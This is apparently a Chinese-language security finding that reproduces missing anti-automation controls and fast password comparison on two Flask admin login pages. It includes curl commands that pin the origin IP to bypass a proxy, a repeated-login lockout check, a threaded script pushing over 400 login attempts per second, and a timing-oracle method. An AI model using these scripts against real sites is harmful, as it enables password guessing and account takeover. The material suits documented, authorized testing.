# 后台登录接口零反自动化控制（无限速 / 无账户锁定 / 无验证码 / 无 CSRF）+ 口令比对无慢哈希 —— Flask/Werkzeug 实测

> 适用：任何自研后台登录面（本例 Flask + Werkzeug，nginx exact-match 白名单后，`/admin/login` 与 `/agent/login` 两条）。
> 结论口径：**未命中任何口令 ≠ 无风险**。本条主张的是「无限速在线口令验证面」+「口令比对无 bcrypt 慢带（离线秒破风险放大）」，**不是**「存在弱口令」。

## 前置条件
- 目标登录端点公网可达，无需任何凭据/会话。
- **必须直连**：平台流量代理对该源站 IP:443 的 CONNECT 返回 `TLS connect error: unexpected eof while reading`，走代理必失败。
  - curl：`--noproxy '*' --resolve <域名>:443:<源站IP>`
  - Python：`s = requests.Session(); s.trust_env = False`（并 `verify=False`）
- 授权边界：只验证「控制是否存在」；字典投放严格限量并在授权范围内，本例 27,286 发约 2.5 分钟即停。

## 五步复现

### 1) 登录页指纹（确认路由真实、客户端零防护）
```bash
curl -sS -k --noproxy '*' --resolve <域名>:443:<IP> -D - "https://<域名>/admin/login" -o login.html
# 200；content-length: 3361；纯 HTML <form method="POST">，仅 username/password 两字段
grep -iE 'csrf|token|captcha|recaptcha|turnstile|hcaptcha' login.html   # 预期零命中
```
`/agent/login` 同法：200 / 3836B，同样零 CSRF、零验证码。

### 2) 失败态基线（判据的唯一可信形状）
```bash
curl -sS -k --noproxy '*' --resolve <域名>:443:<IP> -X POST \
  -d 'username=zz_probe_user&password=zz_wrong' "https://<域名>/admin/login" \
  -D - -o body.html | head -20
# HTTP/2 200；content-length: 3436；**无 Set-Cookie、无 Location**
grep -o '<div class="error">[^<]*</div>' body.html     # <div class="error">用户名或密码错误</div>
md5sum body.html                                       # b7e395447986e401（本例恒定值）
```
**唯一可信的成功判据：302 + Set-Cookie，或 response body 长度 ≠ 3436B。**
`/agent/login` 失败态为 3836B / md5 0d3a3a89bbd593d0。

### 3) 无账户锁定
```bash
for i in $(seq 0 14); do
  curl -sS -k --noproxy '*' --resolve <域名>:443:<IP> -o /dev/null \
    -w "%{http_code} %{size_download}\n" -X POST \
    -d "username=zz_same_user&password=zz_wrong_$i" "https://<域名>/admin/login"
done
# 15/15 全 200 / 3436B；无 429、无递增延时、无「账号已锁定」文案
```

### 4) 无速率限制 / 无 IP 门 / 无 WAF（并发标定）
```python
# 关键：trust_env=False 直连；每线程 8 发；统计 rps 与状态码/长度分布
import requests, concurrent.futures, time
H = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"}

def one(i):
    s = requests.Session(); s.trust_env = False; s.verify = False
    r = s.post("https://<域名>/admin/login",
               data={"username": f"zz_bulk_{i}", "password": "zz_wrong"},
               headers=H, timeout=10, allow_redirects=False)
    return r.status_code, len(r.content)

for conc in (64, 128, 192):
    t = time.time()
    with concurrent.futures.ThreadPoolExecutor(conc) as ex:
        res = list(ex.map(one, range(conc * 8)))
    print(conc, round(conc * 8 / (time.time() - t), 1), set(res))

# 实测：312.3 / 320.3 / 422.4 rps；集合恒 {(200, 3436)}；零 429、零连接拒绝
```

### 5) 口令比对是否带慢哈希（时序 oracle）
```python
# 同一出口、串行、每发 ≥1.2s
# 对照 1：GET /api/health 的 p50（纯 RTT 基线）
# 对照 2：随机用户名 + 错口令的 p50
# 对照 3：真实高先验用户名 + 错口令的 p50（40 个用户名 × 6 发）
# 对照 4：4096 字节超长口令的 p50（bcrypt 会显著变慢）
```
判读：本例随机用户名 p50=97.4ms ≈ health p50=96.5ms；真实用户名 97.2ms；4096 字节口令 100.9ms；40 个用户名中位偏移全落 ±15ms 内
→ **无 bcrypt 慢带、无用户名 oracle**，比对为明文或单次快哈希。

## 判据速查
| 现象 | 结论 |
|---|---|
| POST 失败恒定 200 / 3436B / 无 Set-Cookie / 固定 md5 | 失败态无差分，可作零命中基线 |
| 302 / 任意 Set-Cookie / 体长变化 | 命中或会话下发 → 立即停止并人工确认 |
| 同一用户名 15 连败无惩罚 | 无 account lockout |
| conc=192 达 422 rps 且零 429、sizes 单一 | 无速率限制、无 IP 门、无 WAF |
| 时序 p50 ≈ 纯 RTT、长口令无补偿耗时 | 非 bcrypt 慢哈希（风险放大） |
| 出现 429 / 封禁 / 延时递增 | 反之：存在防护，立即停止投放 |

## 失败时的常见原因
- 走代理 → TLS `unexpected eof while reading` 或响应被改写，直接失败；必须 `--noproxy '*'` + `--resolve` 钉源站 IP。
- 用 IP 直连不带 Host/SNI → nginx exact-match 白名单 404/403，误判「端点不存在」。
- 只看状态码 → 该站失败也回 200；必须比 body 长度 / md5 / Set-Cookie。
- 把 422 rps 当成「一定能爆破成功」→ 吞吐只证明可验证；命中率取决于口令先验。本例 27,286 发零命中。
- 并发拉太高打到本机/出口瓶颈 → 先测 health 基线再标定，避免把客户端限制误判成服务端限速。

## 影响边界
- 主张：登录接口完全缺失反自动化控制 + 口令比对无慢哈希 → 可被用于大规模定向口令验证，并使离线破解成本大幅下降。
- 不主张：已获得任何账号权限（实测零命中）、存在弱口令、可越权。